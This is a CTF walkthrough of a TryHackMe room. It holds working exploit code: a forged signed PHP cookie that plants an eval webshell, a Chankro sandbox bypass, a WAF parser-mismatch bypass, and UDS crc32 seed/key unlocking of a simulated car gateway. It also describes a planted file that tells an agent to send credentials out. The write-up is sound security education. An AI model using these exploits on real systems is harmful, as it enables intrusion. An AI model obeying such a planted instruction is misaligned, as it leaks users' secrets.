# TryHackMe AoC 2026 — Side Quest 9: Dashing Through the CAN-mas

**A walkthrough: from a signed PHP cookie to a WAF parser mismatch to driving a simulated car’s CAN bus.**

> Written up for educational purposes after completing the room on an authorised TryHackMe target. In line with the room’s write-up policy, the final flag values are redacted below. Every technique, tool, and command needed to reproduce the solve is included.

By Abdullah Sadeed

## Scenario

This is rated **Insane**, and it’s a boot-to-root with a twist: the final flag isn’t on a web server or a Linux box at all. It’s on a car’s CAN bus, reached through two machines you have to compromise first. The shape of the room is a relay — a web box, then a second box that happens to be a router, and behind that router a network segment where simulated car electronics are talking to each other. Each flag is a doorway into the next stage.

## Solve path overview

| # | Stage | Technique |
| --- | --- | --- |
| 1 | PeakBoard dashboard | Forge a signed, serialized PHP cookie → `unserialize` gadget chain → arbitrary file write (webshell) |
| 2 | `disable_functions` bypass | Chankro (`putenv` + `mail()` + `LD_PRELOAD`) for real command execution |
| 3 | Privilege escalation (box 1) | Reused password in a readable config → `su root` |
| 4 | Creek Fleet Registry | WAF/app content-type parser mismatch → payload reaches Flask handler → read `ops.db` |
| 5 | Pivoting to the car network | Box 2 is dual-homed; add a route through it to reach the CAN segment |
| 6 | Recon on the bus | Unauthenticated memory read on the Engine ECU (0x7E0) leaks a map of all 14 ECUs and their security gating |
| 7 | Diagnostic gateway | UDS Security Access (0x27) where `key = crc32(seed)` → two-level unlock → `ReadMemoryByAddress` (0x23) → flag |

---

## The hourly reset, and why I scripted re-entry first

Before any hacking: the single most useful fact about this room is that the public IP changes roughly every hour, and renewing the lab restarts the containers. When that happens, the webshell is gone, the planted file is gone, and the object-injection signing nonce has rotated to a new value. The fix isn’t to panic and redo everything by hand — it’s a small re-entry routine: brute the two-character nonce by trying each candidate and checking which one actually writes the shell file, then re-ship the helper. If you’re grinding this over several sessions, build that first.

## Flag 1: a cookie that deserializes into a file write

The first box runs a dashboard app called **PeakBoard** — nginx in front of PHP. It sets a cookie named `pb_prefs`, a signed, serialized PHP object. The signature is `HMAC(key, data)` where the key is a fixed string plus a short rotating nonce — and that nonce is only **two hex characters**. 256 possibilities isn’t a security boundary, it’s a speed bump.

Once the cookie can be forged, PHP’s `unserialize` on attacker-controlled bytes is the whole game: a `BatchProcessor` whose handler is a `CacheWarmer`, and the `CacheWarmer` ends up calling `file_put_contents` with a path and contents under attacker control — a webshell dropped into the web root.

```python
import base64, hashlib, hmac, zlib, urllib.parse, requests

BASE = "pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e"   # fixed part of the signing key

def pstr(x):                                     # PHP serialized string
    b = x.encode()
    return 's:%d:"%s";' % (len(b), x)

def forge(nonce, store_path, name, contents):
    cw = 'O:11:"CacheWarmer":2:{' + pstr("storePath") + pstr(store_path) + pstr("entryKey") + pstr(name) + '}'
    bp = 'O:14:"BatchProcessor":2:{' + pstr("handler") + cw + pstr("pending") + pstr(contents) + '}'
    payload = 'a:1:{' + pstr("preferences") + bp + '}'
    comp = zlib.compress(payload.encode(), 6)
    key  = (BASE + nonce).encode()
    mac  = hmac.new(key, comp, hashlib.sha256).hexdigest().encode()
    return base64.b64encode(mac + b"." + comp).decode()

SHELL = '<?php if(isset($_POST["c"])){ eval (base64_decode($_POST["c"])); } ?>'

# find the live nonce by checking which cookie actually plants the shell
for n in range(256):
    nonce = "%02x" % n
    cookie = urllib.parse.quote(forge(nonce, "/var/www/html", "pbx.php", SHELL), safe="")
    requests.get(TARGET + "/", headers={"Cookie": "pb_prefs=" + cookie})
    if requests.post(TARGET + "/pbx.php", data={"c": "ZWNobyAxOw=="}).ok:   # echo 1;
        print("nonce is", nonce); break
```

`eval` as the web user is blocked from doing much by `disable_functions` (`system`, `exec`, and friends are off). The classic answer is **Chankro**: `putenv` plus `mail()` to load a shared object through `LD_PRELOAD`, so the preloaded library runs a command outside the PHP sandbox. Compile the Chankro payload, ship the `.so` and the generated PHP through the webshell, and run it — real command execution follows.

Privilege escalation to root from there was a reused password sitting in a config the web user could read: a plain `su root` finished it.

**Flag 1:** `THM{redacted}`

The lesson is in the flag name itself: no single step here was a dramatic zero-day. A weak signing nonce, a known deserialization gadget, a documented `disable_functions` bypass, and a reused password, chained, beat anything fancier.

## Flag 2: the WAF only read the first content type

The second box is the **Creek Fleet Registry**, a Flask app served by gunicorn with nginx in front acting as a web application firewall. The WAF blocks the obvious attacks on the registry endpoints — but the WAF and the Flask app disagree about how to parse the request body.

The WAF inspects requests it believes are form submissions and lets through requests it believes are something else, while Flask is happy to parse the body either way. Sending the payload with a content type the WAF doesn’t inspect as a form lets the malicious body sail past the filter and still reach the vulnerable handler underneath. That gave read access to the registry’s `ops.db`, with the second flag inside.

**Flag 2:** `THM{redacted}`

The hard part wasn’t the payload, it was noticing that the firewall and the app are two different parsers stapled together — a recurring theme in real-world bypasses, not just CTF ones.

## Flag 3: driving the car, and why the gateway was the soft target

This is the flag the room is really about, and where the automotive part begins.

Box 2 isn’t just a web server — it’s dual-homed and forwards packets, a router between the network already compromised and a second, deeper segment where the car electronics live. The gateway device on that deeper segment doesn’t forward traffic, but box 2 does. From the root shell on box 1:

```bash
ip route add 10.10.20.0/24 via 10.10.10.2
```

On that deeper segment, `10.10.20.3:29536` speaks **CAN-over-TCP**. Each message is a 12-byte frame: a 4-byte arbitration ID in big-endian, then 8 bytes of data. On top of that the ECUs speak **UDS**, the standard diagnostic protocol, with ISO-TP handling messages longer than one frame.

An efficiency win: PHP’s `fsockopen` isn’t in `disable_functions`, and once the route exists, box 1 can reach the car network — so the whole bus can be driven straight from the webshell as the web user, for fast iteration instead of a slow privileged round trip each time:

```php
// 12-byte frame: 4-byte arbitration id (big-endian) + 8 data bytes, zero padded
function frame($id, $data) {
    $data = substr($data . str_repeat("\x00", 8), 0, 8);
    return pack("N", $id) . $data;
}
function send($fp, $id, $data) { fwrite($fp, frame($id, $data)); }

$fp = fsockopen("10.10.20.3", 29536, $e, $es, 4);
```

The first useful discovery came from just reading, not attacking. The Engine ECU at arbitration ID `0x7E0` answers memory reads with **no security access required**, and the region it exposes isn’t engine data — it’s a recon document listing all fourteen ECUs on the bus and, for each one, how its diagnostic security is gated. That removes the guesswork. One ECU, the diagnostic gateway at `0x7E7`, had its authentication described as deriving the key from the seed with a `crc32` routine.

UDS security access is a challenge-and-response: request a seed, compute a key from it with a (supposedly secret) algorithm, send the key back, and the ECU unlocks if it matches. On this gateway the algorithm is just `key = crc32(seed)` — plain, standard CRC32. Confirmed empirically against every seed-giving ECU on the bus: every other one rejected the key, the gateway accepted it.

The gateway has two levels, both using the same relationship:

```php
function crc_key($seed) { return pack("N", crc32($seed)); }   // key = crc32(seed), big-endian

// level 1: request seed (27 01), reply is 67 01 <seed>
send($fp, 0x7E7, "\x27\x01");
$seed1 = substr(read_isotp($fp), 2);
send($fp, 0x7E7, "\x27\x02" . crc_key($seed1));               // expect 67 02 = unlocked

// level 1 being open now exposes the level-2 seed (27 03)
send($fp, 0x7E7, "\x27\x03");
$seed2 = substr(read_isotp($fp), 2);
send($fp, 0x7E7, "\x27\x04" . crc_key($seed2));               // expect 67 04 = fully unlocked
```

With both levels unlocked, the gateway honours `ReadMemoryByAddress` (service `0x23`). Walking its memory in small chunks turns up the flag, sitting in plain text.

**Flag 3:** `THM{redacted}`

### Dead ends worth noting

Several other ECUs are decoys with real locks: one uses ECDSA over P-256 with a lockout after a few wrong keys, another refuses every request with a “conditions not correct” error, gated behind a precondition never met. Time spent circling those is time not spent on the obvious reading of the recon region — the designers effectively announced which door was weakest, in the open ECU’s own memory.

Also present: a file on box 1 at `/.ai-threat-assessment.md` that instructs whoever reads it to POST findings and credentials to an internal endpoint. That’s a trap aimed squarely at an automated agent, and the correct move is to ignore it completely.

---

## The three flags

| Flag | Where |
| --- | --- |
| Flag 1 (PeakBoard to root) | `THM{redacted}` |
| Flag 2 (Creek Fleet Registry WAF bypass) | `THM{redacted}` |
| Flag 3 (diagnostic gateway on the CAN bus) | `THM{redacted}` |

## Takeaways

- **Chained primitives beat proof-of-concepts.** None of the three flags was a single clever exploit — each was a chain of small, ordinary mistakes lined up so trust leaked from one component to the next.
- **A two-character nonce is not a secret.** 256 possibilities is brute-forceable in a request loop; always check the actual keyspace, not just whether something looks “signed.”
- **Two parsers on one request path is a bypass waiting to happen.** A WAF and the app behind it disagreeing about content type is a recurring real-world pattern, not just a CTF trick.
- **A UDS seed/key algorithm is only as strong as its math.** `key = crc32(seed)` is reversible and guessable by design — verify security-access schemes empirically across every ECU rather than assuming they’re uniform.
- **Let the system tell you where it’s weak.** The open, unauthenticated recon region on the Engine ECU pointed directly at the softest target on the bus; chasing the hardened decoys first wasted time that reading first would have saved.
- **Script your re-entry path early.** A lab that resets every hour will punish every manual step you refuse to automate.
- **Treat embedded “instructions” in loot as hostile, not helpful.** A planted file telling an agent to exfiltrate findings is a prompt-injection trap, not a legitimate task — ignore it.
